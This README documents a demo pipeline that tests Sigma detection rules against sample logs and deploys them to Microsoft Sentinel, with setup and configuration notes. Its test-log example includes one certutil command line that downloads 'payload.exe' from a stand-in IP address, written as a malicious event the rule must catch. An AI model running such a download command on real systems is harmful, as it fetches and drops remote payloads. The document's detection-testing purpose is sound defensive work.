# Detection-as-Code Demo: Sigma to Microsoft Sentinel

A demo CI/CD pipeline for detection rules. Rules are written once in
[Sigma](https://sigmahq.io/), validated on every pull request, and deployed to
Microsoft Sentinel as Scheduled analytics rules when merged to `main`.

## How it works

```
 Pull request ──► Detection CI ──► review + merge ──► Detection CD
                  lint YAML                           build KQL payloads
                  check Sigma syntax                  (approval gate)
                  check metadata                      deploy to Sentinel
                  test against sample logs
                  convert to KQL
```

| Stage | Workflow | Trigger | What it does |
|---|---|---|---|
| CI | `.github/workflows/ci.yml` | Pull request | Lints, validates, tests each rule against sample logs, converts it to KQL and attaches the result as an artifact |
| CD build | `.github/workflows/cd.yml` | Push to `main` | Rebuilds the Sentinel payloads from the merged rules |
| CD deploy | `.github/workflows/cd.yml` | Push to `main`, once enabled | Logs in to Azure with OIDC and creates or updates each rule |

The deploy job is **skipped by default**, so the demo runs without an Azure
subscription. Enable it with the steps under [Connect to Sentinel](#connect-to-sentinel).

## Repository layout

```
rules/windows/            Sigma rules, one file per detection
tests/windows/            Sample logs, one .jsonl file per rule
scripts/test_rules.py     Runs each rule against its sample logs
scripts/sentinel.py       Sigma to KQL conversion and Sentinel payload mapping
scripts/validate_metadata.py   CI gate for required fields and ATT&CK tags
scripts/deploy.py         Dry-run build, or deployment to Sentinel
.github/workflows/        CI and CD pipelines
.github/CODEOWNERS        Required reviewers for rules and pipeline code
```

## Add a detection

1. Create a branch and add a Sigma file under `rules/`.
2. Give it a new UUID in `id` (`python -c "import uuid; print(uuid.uuid4())"`).
   The UUID becomes the Sentinel rule ID, so later edits update the same rule.
3. Include one ATT&CK tactic tag and one technique tag, for example
   `attack.execution` and `attack.t1059.001`.
4. Add a test log at the same path under `tests/` (see [Test logs](#test-logs)).
5. Open a pull request. CI must pass before merge.

## Test logs

Every rule has a log file with the same name under `tests/`, for example
`rules/windows/proc_creation_certutil_download.yml` is tested by
`tests/windows/proc_creation_certutil_download.jsonl`. Each line is one
process-creation event using Sigma field names (`Image`, `CommandLine`,
`ParentImage`), which are the Sysmon Event ID 1 field names:

```json
{"_expect": "match", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://198.51.100.23/payload.exe C:\\Users\\Public\\p.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
{"_expect": "no_match", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\setup.msi SHA256", "ParentImage": "C:\\Windows\\explorer.exe"}
```

- `"_expect": "match"` is malicious activity the rule must detect.
- `"_expect": "no_match"` is a benign look-alike the rule must ignore, usually
  the same binary with normal arguments.

CI fails if a rule has no log file, if a log lacks either kind of event, if a
`match` event is missed, or if a `no_match` event fires. All hosts, users, IP
addresses and domains in the logs are synthetic.

The tests evaluate the Sigma logic with a small matcher in
`scripts/test_rules.py`. They prove the rule logic is right; they do not run
the converted KQL in Sentinel, so field-mapping problems in a real workspace
still need a check there.

## Run locally

```bash
pip install -r requirements.txt
yamllint rules/
sigma check --fail-on-issues -x attacktag -x d3_fendtag rules/
python scripts/validate_metadata.py
python scripts/test_rules.py
python scripts/deploy.py --dry-run        # writes build/*.kql and build/*.json
```

## Connect to Sentinel

1. In Microsoft Entra ID, create an App Registration and add a **federated
   credential** for this repository with entity type *Environment* and the
   name `production`.
2. Give the app the **Microsoft Sentinel Contributor** role on the resource
   group that holds the Sentinel workspace.
3. In the repository settings, add these **secrets**: `AZURE_CLIENT_ID`,
   `AZURE_TENANT_ID`, `AZURE_SUBSCRIPTION_ID`, `SENTINEL_RG`, `SENTINEL_WORKSPACE`.
4. Add the repository **variable** `SENTINEL_DEPLOY` with the value `true`.
5. Optional: create the `production` environment with a required reviewer to
   add a manual approval before each deployment.

Use a test workspace first. The deploy path has been built to the Sentinel
REST API specification but has not been run against a live workspace.

## Configuration

| Setting | Where | Default | Purpose |
|---|---|---|---|
| `SIGMA_PIPELINE` | Repository variable | `azure_monitor` | `azure_monitor` targets native tables such as `SecurityEvent`; `sentinel_asim` targets ASIM parsers such as `imProcessCreate` |
| Schedule | `scripts/sentinel.py` | Every 1 hour, 1 hour lookback | Applied to every rule |
| API version | `scripts/deploy.py` | `2025-09-01` | Sentinel alert rules API |

## Known limits

- Both conversion pipelines are pre-release in the Kusto backend, so some
  Sigma rules will need field fixes. CI shows the failure before merge.
- The `azure_monitor` conversion does not add an `EventID == 4688` filter to
  process-creation rules; add one if the query needs to be narrower.
- Deleting a rule file does not delete the rule from Sentinel.
- Package versions in `requirements.txt` are pinned as a set. Newer pySigma
  releases are incompatible with the Kusto backend.

## Controls this pipeline gives you

- **Change record:** Git history shows who changed each rule, who approved it and when it shipped.
- **Segregation of duties:** CODEOWNERS review plus branch protection on `main`.
- **No stored credentials:** Azure login uses OIDC federation.
- **Rollback:** revert the commit and the pipeline redeploys the previous version.
